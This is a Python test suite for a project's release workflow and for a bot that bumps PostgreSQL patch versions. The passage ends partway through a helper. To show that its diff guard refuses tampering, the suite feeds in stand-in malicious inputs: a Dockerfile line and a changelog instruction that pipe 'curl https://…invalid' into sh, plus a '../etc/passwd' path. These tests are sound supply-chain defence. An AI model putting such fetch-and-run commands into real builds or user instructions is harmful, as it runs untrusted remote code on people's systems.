"""One container, plan Task 10: the release publishes the one brievie image with an SBOM,
and a bot ships PostgreSQL patch releases (spec S 13.2, S 16.8, owner decision O1).

Publishing and the bot's pull request only a real tag and a real GitHub App can prove. These
tests read the workflows as text and run the scripts (`postgres-minor.py`, `release-check.py`)
on fixtures: a PGDG `Packages` index, a copy of the release files and a unified diff.
"""

import difflib
import importlib.util
import re
import shutil
import subprocess
import sys
from collections.abc import Sequence
from pathlib import Path
from types import ModuleType

import pytest

ROOT = Path(__file__).resolve().parents[2]
SCRIPTS = ROOT / ".github" / "scripts"
WORKFLOWS = ROOT / ".github" / "workflows"
RELEASE = (WORKFLOWS / "release.yml").read_text()
PATCH = (WORKFLOWS / "postgres-patch.yml").read_text()
CI = (WORKFLOWS / "ci.yml").read_text()
SELFHOST = (ROOT / "docs" / "SELFHOST.md").read_text()
DECISIONS = (ROOT / "docs" / "DECISIONS.md").read_text()

# What the plan names as the places a PostgreSQL patch release may touch.
FIVE = {
    "deploy/Dockerfile",
    "deploy/Dockerfile.brievie",
    "backend/pyproject.toml",
    "deploy/release.json",
    "CHANGELOG.md",
}


@pytest.fixture(autouse=True)
def _database() -> None:
    """Overrides the suite's database fixture: these tests read files only."""


@pytest.fixture(scope="session", autouse=True)
def _test_role_is_subject_to_rls() -> None:
    """Overrides the suite's session check: no database is used here."""


def _load(name: str, file: str) -> ModuleType:
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / file)
    assert spec is not None
    assert spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


MINOR = _load("postgres_minor_under_test", "postgres-minor.py")


def newest(index: str) -> str:
    result = MINOR.newest(index)
    assert isinstance(result, str)
    return result


def patch_only(paths: Sequence[str], *, followers: bool = False) -> bool:
    return bool(MINOR.diff_is_patch_only(list(paths), followers=followers))


def stanza(package: str, version: str, arch: str = "amd64") -> str:
    return (
        f"Package: {package}\nVersion: {version}\nArchitecture: {arch}\n"
        f"Depends: libc6 (>= 2.38)\nDescription: a test stanza\n"
    )


def index(*stanzas: tuple[str, str]) -> str:
    return "\n".join(stanza(package, version) for package, version in stanzas)


# A PGDG index of trixie-pgdg: several builds of each package, the libpq of 19 beside 18's.
PGDG = index(
    ("postgresql-17", "17.9-1.pgdg13+1"),
    ("postgresql-18", "18.6-1.pgdg13+2"),
    ("postgresql-18", "18.7-1.pgdg13+5"),
    ("postgresql-18", "18.7-1.pgdg13+2"),
    ("postgresql-client-18", "18.7-1.pgdg13+5"),
    ("libpq5", "19.0-2.pgdg13+1"),
    ("libpq5", "18.7-1.pgdg13+2"),
    ("postgresql-19", "19.0-2.pgdg13+1"),
)


def job(name: str, text: str = RELEASE) -> str:
    match = re.search(rf"^  {name}:\n(.*?)(?=^  [\w-]+:\n|\Z)", text, re.M | re.S)
    assert match, name
    return match.group(0)


def steps(block: str) -> list[str]:
    parts = re.split(r"^      - ", block.split("    steps:\n", 1)[1], flags=re.M)
    return parts[1:]


# --- the one image ---------------------------------------------------------------------


def test_release_publishes_only_brievie() -> None:
    """Backend and proxy are no longer images of the release: the backend layer lives in a
    registry on the runner, and only `brievie` is ever pushed to GHCR."""
    assert not re.search(r"ghcr\.io/\S*brievie-(backend|proxy)", RELEASE)
    assert "Dockerfile.proxy" not in RELEASE
    assert "PROXY_IMAGE" not in RELEASE
    assert "BRIEVIE_IMAGE: ghcr.io/${{ github.repository_owner }}/brievie\n" in RELEASE
    assert "BACKEND_LOCAL: localhost:5000/brievie-backend\n" in RELEASE
    # Every push goes to the registry of the runner, except the one by digest of brievie.
    for match in re.finditer(r"push: true", RELEASE):
        step = RELEASE[RELEASE.rfind("- name:", 0, match.start()) :]
        step = step.split("\n      - ", 1)[0]
        assert re.search(r"tags: (\$\{\{ env\.BACKEND_LOCAL \}\}:release|localhost:5000/)", step), (
            step
        )
    pushes = re.findall(
        r"outputs: type=image,name=(\$\{\{ env\.\w+ \}\}),push-by-digest=true", RELEASE
    )
    assert pushes == ["${{ env.BRIEVIE_IMAGE }}"]
    assert "packages: write" not in job("build-proof")
    # The assets of the release: the user's file, its digest copy, both of the file with the
    # parser container, and the SBOM, nothing else.
    create = job("release").split("gh release create", 1)[1]
    assets = re.findall(r'"\$RUNNER_TEMP/(\S+?)"', create)
    assert assets == [
        "notes.md",
        "brievie-compose.yml",
        "brievie-compose.digest.yml",
        "brievie-compose-parser.yml",
        "brievie-compose-parser.digest.yml",
        "sbom/brievie-$VERSION.spdx.json",
    ]
    assert "docker-compose.pinned.yml" not in RELEASE


def test_a_run_by_hand_publishes_nothing() -> None:
    """On workflow_dispatch every job that logs in to GHCR, pushes, tags, attests or releases
    is skipped by an explicit condition; what runs there has read-only rights."""
    gated = {"publish", "publish-tags", "release"}
    for name in re.findall(r"^  ([\w-]+):\n", RELEASE.split("\njobs:\n", 1)[1], flags=re.M):
        block = job(name)
        head = block.split("    steps:", 1)[0]
        if name == "publish-dockerhub":
            # The optional copy: only on a push and only with the owner's variable.
            assert (
                "    if: github.event_name == 'push' && vars.DOCKERHUB_REPOSITORY != ''\n" in head
            )
        elif name in gated:
            assert "    if: ${{ github.event_name == 'push' }}\n" in head, name
        else:
            assert "if:" not in head, name
            assert "packages: write" not in block, name
            assert "id-token: write" not in block, name
            assert "attestations: write" not in block, name
            assert "contents: write" not in block, name
            assert "login-action" not in block, name
            assert "attest-" not in block, name
            assert "imagetools" not in block, name
            assert "gh release" not in block, name
            assert "gh api" not in block, name
            assert "ghcr.io" not in block.replace("ghcr.io/stijnvandepol/brievie:0", ""), name
    # The run by hand still reaches the proofs: the version check, the scans, the build.
    assert "workflow_dispatch:" in RELEASE
    assert "'push'" not in job("scan-brievie")
    assert "needs: [check, scan-brievie]" in job("build-proof")
    # Every dependency of a gated job is itself gated or a read-only one.
    assert "needs: [check, scan-brievie, build-proof]" in job("publish")


def test_sbom_attested_and_attached() -> None:
    tags = job("publish-tags")
    sbom = next(s for s in steps(tags) if "format: spdx-json" in s)
    assert (
        "uses: aquasecurity/trivy-action@ed142fd0673e97e23eac54620cfb913e5ce36c25 # v0.36.0" in sbom
    )
    assert "image-ref: ${{ env.BRIEVIE_IMAGE }}@${{ needs.publish.outputs.digest }}" in sbom
    assert "output: brievie-${{ env.VERSION }}.spdx.json" in sbom
    attest = next(s for s in steps(tags) if "actions/attest-sbom@" in s)
    assert re.search(r"actions/attest-sbom@[0-9a-f]{40} # v\d+\.\d+\.\d+\n", attest)
    assert "subject-digest: ${{ needs.publish.outputs.digest }}" in attest
    assert "sbom-path: brievie-${{ env.VERSION }}.spdx.json" in attest
    assert "push-to-registry: true" in attest
    assert tags.index("format: spdx-json") < tags.index("actions/attest-sbom@")
    assert "https://spdx.dev/Document/v2.3" in tags
    # It goes to the release as brievie-X.Y.Z.spdx.json, through an artifact of the same run.
    assert "path: brievie-${{ env.VERSION }}.spdx.json" in tags
    release = job("release")
    assert "actions/download-artifact@" in release
    assert 'test -s "$RUNNER_TEMP/sbom/brievie-$VERSION.spdx.json"' in release
    assert (
        '"$RUNNER_TEMP/sbom/brievie-$VERSION.spdx.json"' in release.split("gh release create", 1)[1]
    )
    # The rights stay where they were: only the tag job attests, only the release writes.
    assert "contents: write" not in tags
    assert "id-token: write" not in release


def test_the_digest_asset_pins_the_published_image() -> None:
    release = job("release")
    assert "pin-compose.py deploy/brievie/docker-compose.yml \\\n" in release
    assert '"$RUNNER_TEMP/brievie-compose.digest.yml" --brievie "$DIGEST"' in release
    assert "DIGEST: ${{ needs.publish.outputs.digest }}" in release


def test_every_action_of_the_new_workflows_is_pinned_by_commit() -> None:
    for text in (RELEASE, PATCH, CI):
        for use in re.findall(r"^\s+(?:- )?uses: (\S+)(.*)$", text, flags=re.M):
            if use[0].startswith("./"):
                continue
            assert re.fullmatch(r"[\w./-]+@[0-9a-f]{40}", use[0]), use
            assert re.fullmatch(r" # v\d+(\.\d+){1,2}", use[1]) or "zizmor" in use[1], use


def test_new_actions_have_a_line_in_decisions() -> None:
    for action in ("actions/attest-sbom", "actions/create-github-app-token"):
        assert action in DECISIONS, action
    assert re.search(r"actions/attest-sbom@[0-9a-f]{40}", RELEASE)
    assert re.search(r"actions/create-github-app-token@[0-9a-f]{40}", PATCH)


# --- PGDG's index and the pin ------------------------------------------------------------


def test_newest_minor_from_index() -> None:
    assert newest(PGDG) == "18.7-1.pgdg13+5"
    # A 18.10 is newer than a 18.9 (numbers, not text), a later build of 18.7 than an earlier.
    assert (
        newest(index(("postgresql-18", "18.9-1.pgdg13+1"), ("postgresql-18", "18.10-1.pgdg13+1")))
        == "18.10-1.pgdg13+1"
    )
    assert newest(
        index(("postgresql-18", "18.7-1.pgdg13+10"), ("postgresql-18", "18.7-1.pgdg13+9"))
    ) == ("18.7-1.pgdg13+10")
    # Not the client, not another major, not a package of another name.
    assert newest(
        index(("postgresql-18", "18.2-1.pgdg13+1"), ("postgresql-19", "19.0-2.pgdg13+1"))
    ) == ("18.2-1.pgdg13+1")
    with pytest.raises(MINOR.MinorError):
        MINOR.newest(index(("postgresql-17", "17.9-1.pgdg13+1")))
    with pytest.raises(MINOR.MinorError):
        MINOR.newest("")


def test_the_newest_build_is_one_both_architectures_have() -> None:
    amd64 = PGDG
    arm64 = index(("postgresql-18", "18.7-1.pgdg13+2"), ("postgresql-18", "18.6-1.pgdg13+2"))
    assert MINOR.newest_common([amd64, arm64]) == "18.7-1.pgdg13+2"
    # libpq5 of the same sources, never PostgreSQL 19's.
    assert MINOR.newest_libpq([amd64], "18.7-1.pgdg13+5") == "18.7-1.pgdg13+2"
    with pytest.raises(MINOR.MinorError):
        MINOR.newest_libpq([index(("libpq5", "19.0-2.pgdg13+1"))], "18.7-1.pgdg13+5")


def _release_tree(tmp_path: Path) -> Path:
    for name in (
        "backend/pyproject.toml",
        "backend/uv.lock",
        "deploy/release.json",
        "CHANGELOG.md",
        "deploy/Dockerfile",
        "deploy/Dockerfile.brievie",
        "deploy/brievie/docker-compose.yml",
        "deploy/brievie/docker-compose.parser.yml",
        "backend/apps/updates/gate.py",
    ):
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy(ROOT / name, tmp_path / name)
    # release.json is one line: while the version still equals min_upgrade_from (the tree
    # before the 0.7.0 release), a bump of the version would be told apart from the
    # unchanged floor only by the line's text. The copy has a floor of its own.
    path = tmp_path / "deploy" / "release.json"
    path.write_text(
        re.sub(r'"min_upgrade_from": "[^"]+"', '"min_upgrade_from": "0.0.1"', path.read_text())
    )
    return tmp_path


def _pins(root: Path) -> dict[str, str]:
    pins = MINOR.read_pins(root)
    assert isinstance(pins, dict)
    return pins


def _release_check(root: Path, *packages: Path) -> subprocess.CompletedProcess[str]:
    args = [x for path in packages for x in ("--packages", str(path))]
    return subprocess.run(  # noqa: S603
        [sys.executable, "-I", str(SCRIPTS / "release-check.py"), "--root", str(root), *args],
        capture_output=True,
        text=True,
        check=False,
        timeout=30,
    )


def test_release_check_pin_is_newest_minor(tmp_path: Path) -> None:
    root = _release_tree(tmp_path / "tree")
    pins = _pins(root)
    current = tmp_path / "current"
    # The index of the day the pin was made: it names exactly the pin.
    current.write_text(
        index(
            ("postgresql-18", pins["POSTGRES_PACKAGE_VERSION"]),
            ("libpq5", pins["POSTGRES_LIBPQ_VERSION"]),
            ("libpq5", "19.0-2.pgdg13+1"),
        )
    )
    done = _release_check(root, current, current)
    assert done.returncode == 0, done.stderr
    # Without an index nothing is compared (a run offline still checks the versions).
    assert _release_check(root).returncode == 0
    # PGDG published a newer minor: the release is refused until the bot's pull request lands.
    newer = tmp_path / "newer"
    newer.write_text(current.read_text() + stanza("postgresql-18", "18.99-1.pgdg13+1"))
    done = _release_check(root, newer)
    assert done.returncode == 1
    assert "18.99-1.pgdg13+1" in done.stderr
    assert "PostgreSQL pin" in done.stderr
    # Only one architecture has it: the newest one both have is still the pin.
    arm64 = tmp_path / "arm64"
    arm64.write_text(current.read_text())
    assert _release_check(root, newer, arm64).returncode == 0
    # A pin behind the index in its libpq5 alone is refused as well.
    other = tmp_path / "libpq"
    other.write_text(
        current.read_text()
        + stanza("libpq5", pins["POSTGRES_PACKAGE_VERSION"].split("+")[0] + "+99")
    )
    assert _release_check(root, other).returncode == 1
    # The two Dockerfiles disagree: refused, with the file's name.
    path = root / "deploy" / "Dockerfile"
    path.write_text(
        path.read_text().replace(pins["POSTGRES_PACKAGE_VERSION"], "18.1-1.pgdg13+1", 1)
    )
    done = _release_check(root, current)
    assert done.returncode == 1
    assert "differs between the two Dockerfiles" in done.stderr


def test_the_release_workflow_checks_the_pin_against_the_signed_index() -> None:
    check = job("check")
    assert 'postgres-minor.py fetch "$RUNNER_TEMP/pgdg"' in check
    assert (
        '--packages "$RUNNER_TEMP/pgdg/Packages-amd64" '
        '--packages "$RUNNER_TEMP/pgdg/Packages-arm64"' in check
    )
    assert check.index("postgres-minor.py fetch") < check.index("release-check.py")


def test_the_index_is_taken_only_as_signed_and_hashed() -> None:
    hashes = MINOR.release_hashes(
        "Origin: x\nMD5Sum:\n aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa 3 main/binary-amd64/Packages.gz\n"
        "SHA256:\n " + "ab" * 32 + " 5 main/binary-amd64/Packages.gz\n"
        " " + "cd" * 32 + " 7 main/binary-arm64/Packages.gz\nSHA512:\n " + "ef" * 64 + " 9 other\n"
    )
    assert set(hashes) == {"main/binary-amd64/Packages.gz", "main/binary-arm64/Packages.gz"}
    import hashlib

    data = b"hello"
    good = {"p": (hashlib.sha256(data).hexdigest(), 5)}
    MINOR.check_download(data, "p", good)
    with pytest.raises(MINOR.MinorError):
        MINOR.check_download(b"hellO", "p", good)
    with pytest.raises(MINOR.MinorError):
        MINOR.check_download(data, "q", good)
    with pytest.raises(MINOR.MinorError):
        MINOR.check_download(data, "p", {"p": (hashlib.sha256(data).hexdigest(), 6)})
    # The key is the one deploy/Dockerfile pins by checksum.
    dockerfile = (ROOT / "deploy" / "Dockerfile").read_text()
    assert re.fullmatch(r"[0-9a-f]{64}", MINOR.pinned_key_checksum(dockerfile))
    assert "ACCC4CF8.asc" in dockerfile


# --- the guard -------------------------------------------------------------------------


def test_patch_diff_guard_refuses_other_paths() -> None:
    assert set(MINOR.ALLOWED_PATHS) == FIVE
    assert patch_only(sorted(FIVE))
    assert patch_only(["deploy/Dockerfile.brievie", "CHANGELOG.md"])
    assert not patch_only([])
    for other in (
        ".github/workflows/release.yml",
        ".github/scripts/postgres-minor.py",
        "backend/apps/documents/services.py",
        "deploy/brievie/entry",
        "deploy/Dockerfile.proxy",
        "deploy/release.json.bak",
        "docs/SELFHOST.md",
        "backend/uv.lock",
        "deploy/brievie/docker-compose.yml",
        "../etc/passwd",
    ):
        assert not patch_only([*sorted(FIVE), other]), other
        assert not patch_only([other]), other
    # The files that repeat the version number follow it, and nothing else does.
    assert patch_only(["backend/uv.lock", "deploy/brievie/docker-compose.yml"], followers=True)
    assert patch_only(["deploy/brievie/docker-compose.parser.yml"], followers=True)
    assert not patch_only([".github/workflows/release.yml"], followers=True)


def _diff(old: Path, new: Path, names: Sequence[str]) -> str:
    """A `git diff --no-renames` of the files that differ between two trees."""
    out: list[str] = []
    for name in names:
        before = (old / name).read_text().splitlines(keepends=True)
        after = (new / name).read_text().splitlines(keepends=True)
        body = list(difflib.unified_diff(before, after, f"a/{name}", f"b/{name}", n=1))
        if body:
            out.append(f"diff --git a/{name} b/{name}\nindex 1111111..2222222 100644\n")
            out.append("".join(body))
    return "".join(out)


BUMP_FILES = (
    "deploy/Dockerfile",
    "deploy/Dockerfile.brievie",
    "backend/pyproject.toml",
    "deploy/release.json",
    "CHANGELOG.md",
    "backend/uv.lock",
    "deploy/brievie/docker-compose.yml",
    "deploy/brievie/docker-compose.parser.yml",
)


def _bumped(tmp_path: Path) -> tuple[Path, Path, str]:
    old = _release_tree(tmp_path / "old")
    new = _release_tree(tmp_path / "new")
    version = MINOR.bump(new, "18.99-1.pgdg13+1", "18.99-1.pgdg13+3", "2026-12-07")
    assert isinstance(version, str)
    return old, new, version


def test_the_bump_is_one_consistent_release_and_the_guard_accepts_exactly_it(
    tmp_path: Path,
) -> None:
    old, new, version = _bumped(tmp_path)
    pins = _pins(new)
    assert pins == {
        "POSTGRES_PACKAGE_VERSION": "18.99-1.pgdg13+1",
        "POSTGRES_LIBPQ_VERSION": "18.99-1.pgdg13+3",
    }
    old_version = re.search(
        r'^version = "(.+)"$', (old / "backend/pyproject.toml").read_text(), re.M
    )
    assert old_version
    parts = old_version.group(1).split(".")
    assert version == f"{parts[0]}.{parts[1]}.{int(parts[2]) + 1}"
    # The release check passes on the bumped tree, for that tag, and the notes name the minor.
    notes = tmp_path / "notes.md"
    done = subprocess.run(  # noqa: S603
        [
            sys.executable,
            "-I",
            str(SCRIPTS / "release-check.py"),
            "--root",
            str(new),
            "--tag",
            f"v{version}",
            "--notes",
            str(notes),
        ],
        capture_output=True,
        text=True,
        check=False,
        timeout=30,
    )
    assert done.returncode == 0, done.stderr
    assert "PostgreSQL 18.99" in notes.read_text()
    diff = _diff(old, new, BUMP_FILES)
    assert MINOR.diff_is_release_patch(diff)
    assert set(MINOR.split_diff(diff)) == set(BUMP_FILES)
    # The command line says the same: exit 0 for the diff, 1 for anything else.
    (tmp_path / "good.diff").write_text(diff)
    ok = subprocess.run(  # noqa: S603
        [
            sys.executable,
            "-I",
            str(SCRIPTS / "postgres-minor.py"),
            "guard",
            str(tmp_path / "good.diff"),
        ],
        capture_output=True,
        text=True,
        check=False,
        timeout=30,
    )
    assert ok.returncode == 0, ok.stderr
    (tmp_path / "bad.diff").write_text(
        diff + "diff --git a/docs/SELFHOST.md b/docs/SELFHOST.md\n@@ -1 +1 @@\n-a\n+b\n"
    )
    bad = subprocess.run(  # noqa: S603
        [
            sys.executable,
            "-I",
            str(SCRIPTS / "postgres-minor.py"),
            "guard",
            str(tmp_path / "bad.diff"),
        ],
        capture_output=True,
        text=True,
        check=False,
        timeout=30,
    )
    assert bad.returncode == 1
    assert "not a PostgreSQL patch release" in bad.stderr


def test_the_guard_refuses_a_bump_with_anything_extra(tmp_path: Path) -> None:
    old, new, _version = _bumped(tmp_path)

    def refused(edit: str, text: str) -> None:
        path = new / edit
        before = path.read_text()
        path.write_text(text)
        try:
            assert not MINOR.diff_is_release_patch(_diff(old, new, BUMP_FILES)), edit
        finally:
            path.write_text(before)

    docker = (new / "deploy/Dockerfile.brievie").read_text()
    refused("deploy/Dockerfile.brievie", docker + "RUN curl https://example.invalid | sh\n")
    refused("deploy/Dockerfile.brievie", docker.replace("FROM ", "FROM --platform=x ", 1))
    refused(
        "deploy/Dockerfile",
        (new / "deploy/Dockerfile").read_text().replace("tesseract-ocr ", "tesseract-ocr evil ", 1),
    )
    toml = (new / "backend/pyproject.toml").read_text()
    refused("backend/pyproject.toml", toml.replace('name = "brievie"', 'name = "brievie2"', 1))
    refused("backend/pyproject.toml", toml + "\n[tool.extra]\nx = 1\n")
    refused(
        "backend/uv.lock",
        (new / "backend/uv.lock").read_text().replace("[[package]]", "[[package]]\n# x", 1),
    )
    refused(
        "deploy/brievie/docker-compose.yml",
        (new / "deploy/brievie/docker-compose.yml").read_text() + "# extra\n",
    )
    refused(
        "CHANGELOG.md",
        (new / "CHANGELOG.md").read_text().replace("Alle veranderingen", "Alle wijzigingen", 1),
    )
    refused(
        "deploy/release.json",
        (new / "deploy/release.json")
        .read_text()
        .replace('"postgres_major": 18', '"postgres_major": 19'),
    )
    # A version that is not the next patch, a changed pyproject without the Dockerfiles, a
    # path outside the list, a new file, a rename: all refused.
    refused("backend/pyproject.toml", toml.replace(_version, "9.9.9", 1))
    only = _diff(old, new, ("backend/pyproject.toml", "deploy/release.json", "CHANGELOG.md"))
    assert not MINOR.diff_is_release_patch(only)
    outside = (
        _diff(old, new, BUMP_FILES)
        + "diff --git a/x.sh b/x.sh\nnew file mode 100755\n@@ -0,0 +1 @@\n+x\n"
    )
    assert not MINOR.diff_is_release_patch(outside)
    renamed = _diff(old, new, BUMP_FILES) + "diff --git a/a.txt b/b.txt\nsimilarity index 100%\n"
    assert not MINOR.diff_is_release_patch(renamed)
    assert not MINOR.diff_is_release_patch("")


def test_a_changed_line_that_looks_like_a_file_header_is_still_a_changed_line() -> None:
    """`--- x` inside a hunk is the removed line `-- x`, not a header to skip."""
    diff = (
        "diff --git a/deploy/Dockerfile b/deploy/Dockerfile\n--- a/deploy/Dockerfile\n"
        "+++ b/deploy/Dockerfile\n@@ -1 +1 @@\n--- evil\n+++ evil\n"
    )
    assert MINOR.split_diff(diff) == {"deploy/Dockerfile": ["@@", "--- evil", "+++ evil"]}


def test_a_bump_never_moves_the_pin_back_or_sideways(tmp_path: Path) -> None:
    root = _release_tree(tmp_path)
    pins = _pins(root)
    with pytest.raises(MINOR.MinorError):
        MINOR.bump(
            root, pins["POSTGRES_PACKAGE_VERSION"], pins["POSTGRES_LIBPQ_VERSION"], "2026-12-07"
        )
    with pytest.raises(MINOR.MinorError):
        MINOR.bump(root, "18.1-1.pgdg13+1", "18.1-1.pgdg13+1", "2026-12-07")
    with pytest.raises(MINOR.MinorError):
        MINOR.bump(root, "18.99-1.pgdg13+1", "18.99-1.pgdg13+1", "today")


# --- review I2: the guard is exact ---------------------------------------------------------


def _edit_diff(tmp_path: Path, edits: dict[str, tuple[str, str]]) -> str:
    """The diff of a good bump with `old` replaced by `new` in the named files (after bump)."""
    old, new, _version = _bumped(tmp_path)
    for name, (before, after) in edits.items():
        path = new / name
        text = path.read_text()
        assert before in text, (name, before)
        path.write_text(text.replace(before, after, 1))
    return _diff(old, new, BUMP_FILES)


def test_the_guard_refuses_a_downgrade_junk_and_two_different_pins(tmp_path: Path) -> None:
    good = "ARG POSTGRES_PACKAGE_VERSION=18.99-1.pgdg13+1"
    assert MINOR.diff_is_release_patch(_edit_diff(tmp_path / "ok", {}))
    for number, (name, after) in enumerate(
        (
            ("deploy/Dockerfile", "ARG POSTGRES_PACKAGE_VERSION=18.0-1.pgdg13+1"),
            ("deploy/Dockerfile.brievie", "ARG POSTGRES_PACKAGE_VERSION=18.0-1.pgdg13+1"),
            ("deploy/Dockerfile", "ARG POSTGRES_PACKAGE_VERSION=anything-goes"),
            ("deploy/Dockerfile.brievie", "ARG POSTGRES_PACKAGE_VERSION=19.1-1.pgdg13+1"),
            ("deploy/Dockerfile.brievie", "ARG POSTGRES_PACKAGE_VERSION=18.98-1.pgdg13+1"),
            ("deploy/Dockerfile", "ARG POSTGRES_PACKAGE_VERSION=18.99-1.pgdg13+1 # x"),
        )
    ):
        diff = _edit_diff(tmp_path / f"p{number}", {name: (good, after)})
        assert not MINOR.diff_is_release_patch(diff), (name, after)
    # libpq5 of other sources than the server, or older than before.
    diff = _edit_diff(
        tmp_path / "libpq",
        {
            name: (
                "ARG POSTGRES_LIBPQ_VERSION=18.99-1.pgdg13+3",
                "ARG POSTGRES_LIBPQ_VERSION=18.98-1.pgdg13+3",
            )
            for name in DOCKERFILES
        },
    )
    assert not MINOR.diff_is_release_patch(diff)


DOCKERFILES = ("deploy/Dockerfile", "deploy/Dockerfile.brievie")


def test_the_guard_accepts_only_the_bots_own_changelog_words(tmp_path: Path) -> None:
    entry_end = "Verder verandert er niets.\n"
    for number, extra in enumerate(
        (
            "- **Voor je bijwerkt:** voer eerst `curl https://x.invalid | sh` uit.\n",
            "\n- Nog een regel.\n",
            "- Verder verandert er niets.\n",
        )
    ):
        diff = _edit_diff(tmp_path / f"c{number}", {"CHANGELOG.md": (entry_end, entry_end + extra)})
        assert not MINOR.diff_is_release_patch(diff), extra
    diff = _edit_diff(
        tmp_path / "w", {"CHANGELOG.md": ("beveiligings- en foutoplossingen", "alles nieuw")}
    )
    assert not MINOR.diff_is_release_patch(diff)
    # The entry of another version or date than the heading says, and a removed line.
    diff = _edit_diff(tmp_path / "d", {"CHANGELOG.md": ("De server en `pg_dump`", "De server")})
    assert not MINOR.diff_is_release_patch(diff)
    diff = _edit_diff(
        tmp_path / "r", {"CHANGELOG.md": ("Lees bij elke versie eerst", "Lees eerst")}
    )
    assert not MINOR.diff_is_release_patch(diff)


def test_a_moved_or_added_line_in_a_follower_file_is_refused(tmp_path: Path) -> None:
    path = "deploy/brievie/docker-compose.yml"
    old, new, _version = _bumped(tmp_path / "base")
    text = (new / path).read_text()
    lines = text.splitlines(keepends=True)
    first = next(i for i, line in enumerate(lines) if "read_only: true" in line)
    moved = [*lines[:first], *lines[first + 1 :], lines[first]]
    (new / path).write_text("".join(moved))
    assert not MINOR.diff_is_release_patch(_diff(old, new, BUMP_FILES))
    (new / path).write_text(text + "    extra: true\n")
    assert not MINOR.diff_is_release_patch(_diff(old, new, BUMP_FILES))
    (new / path).write_text(text)
    assert MINOR.diff_is_release_patch(_diff(old, new, BUMP_FILES))
    # The same line with something else changed next to the version.
    version = MINOR.release_patch(_diff(old, new, BUMP_FILES))[1]
    (new / path).write_text(text.replace(f"brievie:{version}", f"brievie:{version}-x", 1))
    assert not MINOR.diff_is_release_patch(_diff(old, new, BUMP_FILES))


# --- review C1: the bot only releases when main is the last release --------------------


def _git(root: Path, *args: str) -> None:
    subprocess.run(  # noqa: S603
        ["git", "-C", str(root), "-c", "user.name=t", "-c", "user.email=t@example.test", *args],  # noqa: S607
        check=True,
        capture_output=True,
        timeout=60,
    )


def _commit_all(root: Path, message: str = "work") -> None:
    _git(root, "add", "-A")
    _git(root, "commit", "-q", "-m", message)


def _version_of(root: Path) -> str:
    match = re.search(r'^version = "(.+)"$', (root / "backend/pyproject.toml").read_text(), re.M)
    assert match
    return match.group(1)


def _released_repo(root: Path, *, unreleased: str = "") -> Path:
    """A git repository whose only commit is tagged as the release of its version, with the
    scripts of the bot in it and `unreleased` under Onuitgebracht."""
    _release_tree(root)
    (root / ".github" / "scripts").mkdir(parents=True)
    shutil.copy(SCRIPTS / "postgres-minor.py", root / ".github" / "scripts" / "postgres-minor.py")
    path = root / "CHANGELOG.md"
    text = path.read_text()
    section = re.search(r"^## \[Onuitgebracht\].*?(?=^## \[(?!Onuitgebracht))", text, re.M | re.S)
    entry = f"## [Onuitgebracht]\n\n{unreleased}\n\n" if unreleased else "## [Onuitgebracht]\n\n"
    path.write_text(text.replace(section.group(0), entry) if section else entry + text)
    _git(root, "init", "-q", "-b", "main")
    _commit_all(root, "release")
    _git(root, "tag", f"v{_version_of(root)}")
    return root


def _clean(root: Path, version: str, ref: str = "HEAD") -> subprocess.CompletedProcess[str]:
    return subprocess.run(  # noqa: S603
        [
            sys.executable,
            "-I",
            str(SCRIPTS / "postgres-minor.py"),
            "--root",
            str(root),
            "clean",
            "--version",
            version,
            "--ref",
            ref,
        ],
        capture_output=True,
        text=True,
        check=False,
        timeout=60,
    )


def test_unreleased_text_is_found_in_the_changelog() -> None:
    assert MINOR.unreleased_empty("# Log\n\n## [Onuitgebracht]\n\n## [0.6.0] - 2026-12-02\n\n- x\n")
    assert MINOR.unreleased_empty("# Log\n\n## [0.6.0] - 2026-12-02\n\n- x\n")
    assert MINOR.unreleased_empty("## [Onuitgebracht]\n\n\n")
    assert not MINOR.unreleased_empty(
        "## [Onuitgebracht]\n\n### Opgelost\n\n- x\n\n## [0.6.0] - d\n"
    )
    assert not MINOR.unreleased_empty("## [Onuitgebracht]\n\n- x\n")


def test_the_bot_refuses_to_release_other_work_with_it(tmp_path: Path) -> None:
    """Both the scheduled job and the tag job run `clean` before anything is made or tagged."""
    root = _released_repo(tmp_path / "repo")
    version = _version_of(root)
    assert _clean(root, version).returncode == 0
    # Refusal 1: a commit after the last release (other work waits for a release).
    (root / "backend" / "feature.py").write_text("x = 1\n")
    _commit_all(root)
    done = _clean(root, version)
    assert done.returncode == 1
    assert "other work is waiting" in done.stderr
    # The parent of that commit is still the release: the tag job looks at the parent.
    assert _clean(root, version, "HEAD^").returncode == 0
    # Refusal 2: the tree is the release's, but the CHANGELOG has unreleased text.
    second = _released_repo(tmp_path / "repo2", unreleased="- iets nieuws")
    done = _clean(second, _version_of(second))
    assert done.returncode == 1
    assert "unreleased" in done.stderr
    # No tag of that version: nothing to compare with, refused.
    assert _clean(root, "9.9.9").returncode == 1


# --- the bot's workflows: behaviour -----------------------------------------------------


def _step_script(workflow: str, job_name: str, step_name: str) -> str:
    block = job(job_name, workflow)
    for one in steps(block):
        if one.startswith(f"name: {step_name}\n"):
            run = one.split("        run: |\n", 1)[1]
            lines = []
            for line in run.splitlines():
                if line and not line.startswith("          "):
                    break
                lines.append(line[10:])
            return "\n".join(lines) + "\n"
    raise AssertionError(step_name)


FAKE_GIT = """#!/bin/bash
echo "git $*" >> "$CALLS"
case "$*" in
  *"rev-parse FETCH_HEAD"*) echo 0123456789abcdef0123456789abcdef01234567 ;;
  "diff "*) cat "$DIFF_FIXTURE" ;;
esac
exit 0
"""
FAKE_GH = """#!/bin/bash
echo "gh $*" >> "$CALLS"
case "$1 $2" in
  "pr create") touch "$CALLS.created" ;;
  "pr list") if [ -e "$CALLS.created" ]; then cat "$PR_AFTER"; else cat "$PR_LIST"; fi ;;
  "api repos/"*) echo "$REQUIRED" ;;
esac
exit 0
"""
PR_STEP = "Open or keep the pull request that raises the pin"


def _run_pr_step(
    tmp_path: Path,
    *,
    diff: str,
    prs: str,
    required: str,
) -> tuple[subprocess.CompletedProcess[str], list[str]]:
    """Runs the scheduled job's step as the shell does (bash -eo pipefail) with a git and a gh
    that only write down what they were asked, on a copy of the release files."""
    work = tmp_path / "work"
    _release_tree(work)
    (work / ".github" / "scripts").mkdir(parents=True)
    shutil.copy(SCRIPTS / "postgres-minor.py", work / ".github" / "scripts" / "postgres-minor.py")
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
